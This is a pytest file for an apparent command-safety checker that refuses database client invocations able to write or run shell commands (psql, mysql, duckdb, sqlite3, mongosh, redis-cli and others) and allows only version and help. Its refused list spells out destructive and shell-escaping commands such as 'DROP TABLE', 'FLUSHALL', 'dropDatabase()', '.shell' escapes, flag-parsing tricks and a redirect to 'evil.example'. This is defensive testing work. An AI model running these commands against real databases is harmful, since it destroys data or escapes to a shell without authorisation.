"""Database clients (#282): psql, mysql, mariadb, duckdb, sqlite3, mongosh, redis-cli...

A database client runs SQL or client commands, from its options, its operands or its input,
and both can write: ``DROP TABLE``, ``SELECT lo_export(...)``, a function with side
effects, ``\\!`` / ``system`` / ``.shell`` (a shell command), ``.output FILE``, or a dump
written to a file. Which SQL only reads cannot be shown from the text, so every use is
refused except printing the client's version or help.
"""

import pytest

from openloops.predicate_safety import write_effect

REFUSED = [
    # SQL or client commands from an option
    'psql -c "DROP TABLE t"',
    'psql -c "\\! touch x"',
    'psql -X -c "select 1"',
    'psql --command="select 1"',
    "psql -f q.sql",
    "psql -l",
    'mysql -e "DELETE FROM t"',
    'mysql -e "system touch x"',
    'mysql --execute="select 1"',
    'mariadb -e "select 1"',
    'duckdb -c ".shell touch x"',
    'duckdb -cmd ".shell touch x" db.duckdb',
    'duckdb db.duckdb "select 1"',
    'sqlite3 db ".shell touch x"',
    'sqlite3 db ".output x" "select 1"',
    'sqlite3 db "select 1"',
    'mongosh --eval "db.dropDatabase()"',
    'mongo --eval "x"',
    "redis-cli FLUSHALL",
    "redis-cli GET k",
    'clickhouse-client --query "select 1"',
    'sqlcmd -Q "select 1"',
    'cqlsh -e "select 1"',
    'snowsql -q "select 1"',
    'usql pg://x -c "select 1"',
    "sqlite-utils query db.db 'select 1'",
    # SQL from the input
    'psql <<< "DROP TABLE t"',
    'echo "DROP TABLE t" | psql',
    "mysql db < dump.sql",
    "duckdb < q.sql",
    # an interactive client, or a dump written to a file
    "psql",
    "pgcli db",
    "litecli db",
    "mycli db",
    "pg_dump -f out.sql db",
    "pg_dump db",
    "pg_dumpall",
    "pg_restore -d db dump",
    "mysqldump db",
    "mongodump",
    "mongorestore",
    # wrapped
    'env psql -c "select 1"',
    'sudo -u postgres psql -c "DROP TABLE t"',
    "ssh h 'psql -c \"DROP TABLE t\"'",
    '/usr/local/bin/psql -c "DROP TABLE t"',
    # found by the adversarial review: `-version` / `-help` are flags only to sqlite3 and
    # duckdb; to psql `-version` is `-v ersion` and then SQL from the input runs
    "echo 'DROP TABLE t' | psql -version",
    "echo 'x' | psql -help",
    "psql -h elp",
    "pg_dump -version",
    "pg_dump -help",
    "mysql -help",
    "mysqldump -version",
    "usql -version",
    "sqlcmd -version",
    # the clients as python modules
    'python3 -m sqlite3 x.db "DROP TABLE t"',
    'echo "DROP TABLE t" | python3 -m sqlite3 x.db',
    "python3 -m sqlite_utils query db.db x",
    "python3 -m pgcli db",
    "python3 -m litecli db",
    "python3 -m mycli db",
    # their variables point them at another host, an option file or a startup script
    "cat f | PGHOST=evil.example psql --version",
    "PGSERVICEFILE=./s psql --version",
    "MYSQL_TEST_LOGIN_FILE=./f mysql --version",
    "SQLCMDINI=./x.sql sqlcmd --version",
    "REDISCLI_RCFILE=./r redis-cli --version",
    "MONGOSH_RUN_NODE_SCRIPT=1 mongosh --version",
    "export MONGOSH_RUN_NODE_SCRIPT=1; mongosh --version",
    "CQLSHRC=./c cqlsh --version",
    "LITECLIRC=./c litecli --version",
    # single-purpose database tools
    "dropdb x",
    "createdb x",
    "dropuser x",
    "vacuumdb --all",
    "reindexdb x",
    "pg_ctl stop -D data",
    "pg_ctlcluster 16 main stop",
    "pg_dropcluster 16 main",
    "initdb -D d",
    "pg_basebackup -D out",
    "pgbench -i",
    "pg_upgrade",
    "mysqladmin drop db",
    "mariadb-admin drop db",
    "mysqlsh --py -e x",
    "mysqlimport db f",
    "mysqlcheck --repair db",
    "mysqlbinlog --result-file=x",
    "mongofiles delete f",
    "mongod",
    "redis-server",
    "keydb-cli FLUSHALL",
    "ysqlsh -c x",
    'sqlcipher db ".shell touch x"',
    'spatialite db ".shell touch x"',
    "isql dsn",
    "sqlplus u/p",
    "trino --execute x",
    "beeline -e x",
    "hive -e x",
    "spark-sql -e x",
    "impala-shell -q x",
    "cypher-shell x",
    "arangosh",
    "mssql-cli -Q x",
    "csvsql --insert f.csv",
    "sql2csv --query x",
    "datasette db",
]

READS = [
    "psql --version",
    "psql -V",
    "psql --help",
    "mysql --version",
    "mysql -V",
    "mariadb --version",
    "duckdb --version",
    "duckdb -version",
    "sqlite3 --version",
    "sqlite3 -version",
    "redis-cli --version",
    "mongosh --version",
    "pg_dump --version",
    "clickhouse-client --version",
    "cqlsh --version",
    "sqlite3 -help",
    "duckdb -help",
    "psql -?",
    "pg_dump -V",
    "mysqldump -V",
    "dropdb --version",
    "pg_ctl --version",
    "mysqladmin --version",
    "pg_isready",
    "python3 -m json.tool f.json",
]


@pytest.mark.parametrize("command", REFUSED)
def test_a_database_client_that_runs_sql_is_refused(command):
    assert write_effect(command) != "", command


@pytest.mark.parametrize("command", READS)
def test_its_version_and_help_still_read(command):
    assert write_effect(command) == "", (command, write_effect(command))
